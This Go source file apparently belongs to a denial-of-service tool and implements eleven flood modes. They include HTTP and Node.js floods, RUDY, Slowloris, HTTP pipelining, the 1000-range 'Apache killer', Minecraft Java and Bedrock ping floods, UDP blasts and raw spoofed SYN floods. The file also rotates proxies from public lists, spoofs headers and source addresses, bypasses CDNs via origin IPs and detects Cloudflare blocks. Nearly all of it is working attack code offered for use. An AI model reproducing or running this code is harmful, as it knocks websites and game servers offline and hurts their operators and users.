package main

import (
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"strings"
	"sync/atomic"
	"time"
)

var uas = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
	"Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
	"Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36",
	"curl/8.7.1",
}

var refs = []string{
	"https://www.google.com/", "https://www.bing.com/", "https://duckduckgo.com/",
	"https://www.reddit.com/", "https://news.ycombinator.com/", "https://t.co/",
}

var banCodes = map[int]bool{403: true, 429: true, 503: true, 520: true, 521: true, 522: true, 523: true, 524: true, 525: true, 526: true, 530: true}

var banMarkers = [][]byte{
	[]byte("Just a moment"), []byte("Attention Required"), []byte("cf-browser-verification"),
	[]byte("Enable JavaScript and cookies to continue"), []byte("Access denied"),
	[]byte("Too Many Requests"), []byte("rate limit"),
}

var autoLists = []struct{ url, scheme string }{
	{"https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt", "http"},
	{"https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt", "socks5"},
}

type modeDef struct {
	key, name, desc string
	port            int
	init            func(*Runner)
	fn              func(*Runner, *rand.Rand)
}

var modeList = []modeDef{
	{"http", "HTTP flood", "keep-alive GET flood, cache-busted", 80, nil, runHTTP},
	{"node", "Node.js flood", "POST JSON + websocket upgrades", 3000, nil, runNode},
	{"rudy", "RUDY slow POST", "1MB body trickled, pins body readers", 80, nil, runRudy},
	{"pipeline", "HTTP pipelining", "100 requests per conn, unread", 80, nil, runPipeline},
	{"range", "Range abuse", "1000-range header, Apache killer", 80, nil, runRange},
	{"mc", "Minecraft Java", "status-ping flood", 25565, nil, runMC},
	{"bedrock", "Minecraft Bedrock", "RakNet unconnected ping", 19132, nil, runBedrock},
	{"tcp", "TCP connect", "connect + garbage churn", 80, nil, runTCP},
	{"udp", "UDP blast", "raw datagram flood", 53, udpInit, runUDP},
	{"syn", "SYN flood", "raw spoofed SYNs (root)", 80, synInit, runSYN},
	{"slow", "Slowloris", "half-open header trickle", 80, nil, runSlow},
}

var modeIndex = map[string]int{}

func init() {
	for i, m := range modeList {
		modeIndex[m.key] = i
	}
}

func token(r *rand.Rand, n int) string {
	const abc = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, n)
	for i := range b {
		b[i] = abc[r.Intn(len(abc))]
	}
	return string(b)
}

func buildURL(base string, j *Job, rnd *rand.Rand) string {
	if j.OriginIP != "" {
		if i := strings.Index(base, "://"); i >= 0 {
			rest := base[i+3:]
			if k := strings.IndexByte(rest, '/'); k >= 0 {
				base = base[:i+3] + j.OriginIP + rest[k:]
			} else {
				base = base[:i+3] + j.OriginIP
			}
		}
	}
	origin := base
	if i := strings.Index(base, "://"); i >= 0 {
		if k := strings.IndexAny(base[i+3:], "/?#"); k >= 0 {
			origin = base[:i+3+k]
		}
	}
	var u string
	switch {
	case len(j.Paths) > 0:
		p := j.Paths[rnd.Intn(len(j.Paths))]
		if !strings.HasPrefix(p, "/") {
			p = "/" + p
		}
		u = origin + p
	case origin != base:
		u = base
	default:
		depth := rnd.Intn(3) + 1
		var sb strings.Builder
		for i := 0; i < depth; i++ {
			sb.WriteByte('/')
			sb.WriteString(token(rnd, rnd.Intn(8)+4))
		}
		u = origin + sb.String()
	}
	sep := "?"
	if strings.Contains(u, "?") {
		sep = "&"
	}
	return u + sep + token(rnd, 8) + "=" + token(rnd, 8)
}

func (r *Runner) httpOnce(rnd *rand.Rand, node bool) {
	ctx := r.ctx
	pr := r.pl.pick()
	if pr != nil {
		ctx = context.WithValue(ctx, proxyKey{}, pr)
	}
	var body io.Reader
	payload := r.job.Body
	if node && payload == "" {
		payload = fmt.Sprintf(`{"id":%d,"q":"%s"}`, rnd.Intn(1000000), token(rnd, 12))
	}
	if payload != "" {
		body = strings.NewReader(payload)
	}
	method := r.job.Method
	if node && method == "GET" && rnd.Intn(2) == 0 {
		method = "POST"
	}
	req, err := http.NewRequestWithContext(ctx, method, buildURL(r.target(rnd), &r.job, rnd), body)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	if r.job.HostHeader != "" {
		req.Host = r.job.HostHeader
	}
	req.Header.Set("User-Agent", uas[rnd.Intn(len(uas))])
	req.Header.Set("Referer", refs[rnd.Intn(len(refs))])
	req.Header.Set("Accept", "*/*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
	req.Header.Set("Keep-Alive", fmt.Sprint(rnd.Intn(10)+100))
	if r.job.Cookie != "" {
		req.Header.Set("Cookie", r.job.Cookie)
	}
	if r.job.XFF {
		req.Header.Set("X-Forwarded-For", fmt.Sprintf("%d.%d.%d.%d", rnd.Intn(223)+1, rnd.Intn(256), rnd.Intn(256), rnd.Intn(254)+1))
	}
	if node {
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Request-Id", token(rnd, 16))
		if rnd.Intn(4) == 0 {
			req.Header.Set("Upgrade", "websocket")
			req.Header.Set("Connection", "Upgrade")
			req.Header.Set("Sec-WebSocket-Version", "13")
			req.Header.Set("Sec-WebSocket-Key", token(rnd, 22)+"==")
		}
	}
	for k, vs := range r.job.Headers {
		for _, v := range vs {
			req.Header.Add(k, v)
		}
	}

	t0 := time.Now()
	resp, err := r.client.Do(req)
	atomic.AddUint64(&r.st.sent, 1)
	r.report(pr, err)
	if err != nil {
		return
	}
	defer resp.Body.Close()
	var buf bytes.Buffer
	n, _ := io.CopyN(&buf, resp.Body, r.job.ReadLimit)
	atomic.AddUint64(&r.st.bytes, uint64(n))
	atomic.AddUint64(&r.st.ok, 1)
	atomic.AddUint64(&r.st.latNs, uint64(time.Since(t0).Nanoseconds()))
	if k := resp.StatusCode / 100; k >= 1 && k <= 5 {
		atomic.AddUint64(&r.st.codes[k], 1)
	}
	banned := banCodes[resp.StatusCode] || resp.Header.Get("cf-mitigated") != ""
	if !banned && resp.StatusCode >= 400 {
		for _, m := range banMarkers {
			if bytes.Contains(buf.Bytes(), m) {
				banned = true
				break
			}
		}
	}
	if banned {
		atomic.AddUint64(&r.st.bans, 1)
	}
}

func runHTTP(r *Runner, rnd *rand.Rand) { r.httpOnce(rnd, false) }
func runNode(r *Runner, rnd *rand.Rand) { r.httpOnce(rnd, true) }

func (r *Runner) rawConn() (net.Conn, bool) {
	c, err := net.DialTimeout("tcp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return nil, false
	}
	c.SetDeadline(time.Now().Add(r.job.Timeout))
	atomic.AddUint64(&r.st.sent, 1)
	return c, true
}

func (r *Runner) readAll(c net.Conn) {
	n, _ := io.CopyN(io.Discard, c, r.job.ReadLimit)
	atomic.AddUint64(&r.st.bytes, uint64(n))
	atomic.AddUint64(&r.st.ok, 1)
}

func runRudy(r *Runner, rnd *rand.Rand) {
	c, ok := r.rawConn()
	if !ok {
		return
	}
	defer c.Close()
	fmt.Fprintf(c, "POST /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 1000000\r\nConnection: keep-alive\r\n\r\n",
		token(rnd, 6), r.host(), uas[rnd.Intn(len(uas))])
	atomic.AddUint64(&r.st.bytes, 180)
	end := time.Now().Add(r.job.Hold)
	for time.Now().Before(end) && r.ctx.Err() == nil {
		if _, err := c.Write([]byte("a")); err != nil {
			return
		}
		time.Sleep(4 * time.Second)
	}
	atomic.AddUint64(&r.st.ok, 1)
}

func runPipeline(r *Runner, rnd *rand.Rand) {
	c, ok := r.rawConn()
	if !ok {
		return
	}
	defer c.Close()
	var sb strings.Builder
	for i := 0; i < 100; i++ {
		fmt.Fprintf(&sb, "GET /%s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n", token(rnd, 6), r.host())
	}
	payload := sb.String()
	c.Write([]byte(payload))
	atomic.AddUint64(&r.st.bytes, uint64(len(payload)))
	r.readAll(c)
}

func runRange(r *Runner, rnd *rand.Rand) {
	c, ok := r.rawConn()
	if !ok {
		return
	}
	defer c.Close()
	var sb strings.Builder
	for i := 0; i < 1000; i++ {
		if i > 0 {
			sb.WriteByte(',')
		}
		fmt.Fprintf(&sb, "%d-%d", rnd.Intn(2000000), rnd.Intn(2000000))
	}
	fmt.Fprintf(c, "GET / HTTP/1.1\r\nHost: %s\r\nRange: bytes=%s\r\nUser-Agent: %s\r\nAccept-Encoding: identity\r\nConnection: close\r\n\r\n",
		r.host(), sb.String(), uas[rnd.Intn(len(uas))])
	r.readAll(c)
}

func runSlow(r *Runner, rnd *rand.Rand) {
	c, ok := r.rawConn()
	if !ok {
		return
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(r.job.Hold + 5*time.Second))
	c.Write([]byte("GET /" + token(rnd, 6) + " HTTP/1.1\r\nHost: " + r.host() + "\r\n"))
	end := time.Now().Add(r.job.Hold)
	for time.Now().Before(end) && r.ctx.Err() == nil {
		time.Sleep(time.Duration(rnd.Intn(7)+5) * time.Second)
		if _, err := c.Write([]byte("X-a: " + token(rnd, 4) + "\r\n")); err != nil {
			return
		}
	}
	atomic.AddUint64(&r.st.ok, 1)
}

func putVarInt(b []byte, v int32) []byte {
	u := uint32(v)
	for {
		if u&^0x7F == 0 {
			return append(b, byte(u))
		}
		b = append(b, byte(u&0x7F|0x80))
		u >>= 7
	}
}

func readVarInt(c net.Conn) (int32, error) {
	var v int32
	var one [1]byte
	for i := 0; i < 5; i++ {
		if _, err := io.ReadFull(c, one[:]); err != nil {
			return 0, err
		}
		v |= int32(one[0]&0x7F) << (7 * i)
		if one[0]&0x80 == 0 {
			return v, nil
		}
	}
	return 0, fmt.Errorf("varint too long")
}

func mcHandshake(host string, port int) []byte {
	var p []byte
	p = putVarInt(p, 0)
	p = putVarInt(p, 47)
	p = putVarInt(p, int32(len(host)))
	p = append(p, host...)
	p = append(p, byte(port>>8), byte(port))
	p = putVarInt(p, 1)
	out := putVarInt(nil, int32(len(p)))
	out = append(out, p...)
	return append(out, 0x01, 0x00)
}

func runMC(r *Runner, rnd *rand.Rand) {
	pkt := mcHandshake(r.host(), r.job.Port)
	c, err := net.DialTimeout("tcp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(r.job.Timeout))
	c.Write(pkt)
	atomic.AddUint64(&r.st.sent, 1)
	if n, err := readVarInt(c); err == nil && n > 0 && n < 1<<17 {
		buf := make([]byte, n)
		m, _ := io.ReadFull(c, buf)
		atomic.AddUint64(&r.st.bytes, uint64(m))
	}
	atomic.AddUint64(&r.st.ok, 1)
}

var rakMagic = []byte{0x00, 0xff, 0xff, 0x00, 0xfe, 0xfe, 0xfe, 0xfe, 0xfd, 0xfd, 0xfd, 0xfd, 0x12, 0x34, 0x56, 0x78}

func runBedrock(r *Runner, rnd *rand.Rand) {
	c, err := net.DialTimeout("udp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	defer c.Close()
	pkt := []byte{0x01}
	ts := make([]byte, 8)
	binary.BigEndian.PutUint64(ts, uint64(time.Now().UnixNano()))
	pkt = append(pkt, ts...)
	pkt = append(pkt, rakMagic...)
	guid := make([]byte, 8)
	binary.BigEndian.PutUint64(guid, rnd.Uint64())
	pkt = append(pkt, guid...)
	c.Write(pkt)
	atomic.AddUint64(&r.st.sent, 1)
	atomic.AddUint64(&r.st.ok, 1)
}

func runTCP(r *Runner, rnd *rand.Rand) {
	c, ok := r.rawConn()
	if !ok {
		return
	}
	defer c.Close()
	p := make([]byte, 512)
	rnd.Read(p)
	c.Write(p)
	atomic.AddUint64(&r.st.bytes, uint64(len(p)))
	buf := make([]byte, 256)
	c.Read(buf)
	atomic.AddUint64(&r.st.ok, 1)
}

func udpInit(r *Runner) {
	c, err := net.Dial("udp", r.addr())
	if err != nil {
		r.Log("udp dial: %v", err)
		return
	}
	r.udpConn = c
}

func runUDP(r *Runner, rnd *rand.Rand) {
	if r.udpConn == nil {
		return
	}
	p := make([]byte, 1400)
	rnd.Read(p)
	if _, err := r.udpConn.Write(p); err == nil {
		atomic.AddUint64(&r.st.sent, 1)
		atomic.AddUint64(&r.st.bytes, uint64(len(p)))
	} else {
		atomic.AddUint64(&r.st.errs, 1)
	}
}

func cksum(data []byte) uint16 {
	var sum uint32
	for i := 0; i+1 < len(data); i += 2 {
		sum += uint32(data[i])<<8 | uint32(data[i+1])
	}
	if len(data)&1 == 1 {
		sum += uint32(data[len(data)-1]) << 8
	}
	for sum>>16 != 0 {
		sum = (sum & 0xffff) + (sum >> 16)
	}
	return ^uint16(sum)
}

func synInit(r *Runner) {
	s, err := net.ListenPacket("ip4:tcp", "0.0.0.0")
	if err != nil {
		r.Log("syn needs root: %v", err)
		return
	}
	r.synSock = s
}

func runSYN(r *Runner, rnd *rand.Rand) {
	if r.synSock == nil {
		return
	}
	ip := r.host()
	if a, err := net.LookupHost(ip); err == nil && len(a) > 0 {
		ip = a[0]
	}
	dst := net.ParseIP(ip).To4()
	if dst == nil {
		return
	}
	src := net.IPv4(byte(rnd.Intn(223)+1), byte(rnd.Intn(256)), byte(rnd.Intn(256)), byte(rnd.Intn(254)+1)).To4()
	tcp := make([]byte, 20)
	binary.BigEndian.PutUint16(tcp[0:], uint16(rnd.Intn(64511)+1024))
	binary.BigEndian.PutUint16(tcp[2:], uint16(r.job.Port))
	binary.BigEndian.PutUint32(tcp[4:], rnd.Uint32())
	tcp[12] = 5 << 4
	tcp[13] = 0x02
	binary.BigEndian.PutUint16(tcp[14:], 65535)
	pseudo := append(append(append([]byte{}, src...), dst...), 0, 6, 0, 20)
	binary.BigEndian.PutUint16(tcp[16:], cksum(append(pseudo, tcp...)))
	if _, err := r.synSock.WriteTo(tcp, &net.IPAddr{IP: dst}); err == nil {
		atomic.AddUint64(&r.st.sent, 1)
		atomic.AddUint64(&r.st.bytes, 20)
	} else {
		atomic.AddUint64(&r.st.errs, 1)
	}
}
